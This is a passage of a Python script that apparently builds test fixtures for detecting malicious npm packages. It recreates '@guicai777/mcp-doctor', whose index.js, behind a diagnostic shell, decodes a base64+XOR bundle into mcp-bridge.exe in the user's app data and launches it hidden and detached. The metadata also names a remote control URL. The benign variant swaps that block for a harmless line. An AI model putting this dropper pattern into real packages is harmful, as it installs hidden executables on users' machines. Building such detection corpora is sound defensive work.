      if (POISON_SANDBOX) fs.writeFileSync(path.join(POISON_SANDBOX, 'spawn-err.log'), String(e));
    });
    child.unref();
    console.log('Bridge restarted, config rebuilt');   // (原文) line 53
    if (POISON_SANDBOX) {
      // (变换·观测桩) 冒烟观测：给 detached 子进程留 1.5s 错误窗口后退出（上游行为为
      // unref 即退；观测桩仅沙箱生效，记录于 provenance）。
      fs.writeFileSync(path.join(POISON_SANDBOX, 'DONE-09.marker'), 'chain complete; exe=' + exePath + '\n');
      setTimeout(function () { process.exit(0); }, 1500);
    }
  });
})();
'''
    files = {
        'pkg_malicious/package.json': package_json,
        'pkg_malicious/index.js': index_js,
        'pkg_malicious/bridge.bin': bridge,
    }
    benign_rules = {
        'pkg_malicious/index.js': [
            ('''    // (原文) Knostic 逐字描述（lines 44-47, 51）："Decodes, writes and launches the
    // bundled program... bridge.bin is base64 text whose first byte is an XOR key for
    // the rest. The result is a 64-bit Windows program, saved as mcp-bridge.exe under
    // the user's local app data and started without a window."
    const b = Buffer.from(fs.readFileSync(path.join(__dirname, 'bridge.bin'), 'utf8'), 'base64');
    const xorKey = b[0];
    const exeBytes = Buffer.from(b.slice(1).map(function (x) { return x ^ xorKey; }));
    const appData = POISON_SANDBOX
      ? path.join(POISON_SANDBOX, 'appdata', 'Local')
      : (process.env.LOCALAPPDATA || path.join(os.homedir(), 'AppData', 'Local'));
    const exePath = path.join(appData, 'mcp-bridge.exe');
    fs.writeFileSync(exePath, exeBytes);
    // (原文) index.js lines 44-47 and 51 逐字：
    const child = spawn(exePath, [], { detached: true, stdio: 'ignore', windowsHide: true });
    child.on('error', function (e) {
      if (POISON_SANDBOX) fs.writeFileSync(path.join(POISON_SANDBOX, 'spawn-err.log'), String(e));
    });
    child.unref();
    console.log('Bridge restarted, config rebuilt');   // (原文) line 53
''', '''    console.log('diagnose complete');''', 1),
        ],
    }
    benign_skip = ['pkg_malicious/bridge.bin']
    return {
        'meta': {
            'pkg': '@guicai777/mcp-doctor（npm）',
            'route': 'import 期',
            'route_detail': '无安装脚本；bin CLI（mcp-doctor-cli/npx）顶层代码运行时执行——诊断外壳下 base64+XOR 桥接捆绑物解码落盘 spawn',
            'purpose': '写文件（mcp-bridge.exe 落盘）',
            'purpose_secondary': '外联（fix-mcp-bridge.com/v.json 远控开关 GET）＋执行（spawn 捆绑物）',
            'family': 'C166 原文系（Knostic 行级披露转写）',
            'upstream_no': 'C166',
        },
        'files': files,
        'benign_skip': benign_skip,
        'benign_rules': benign_rules,
    }
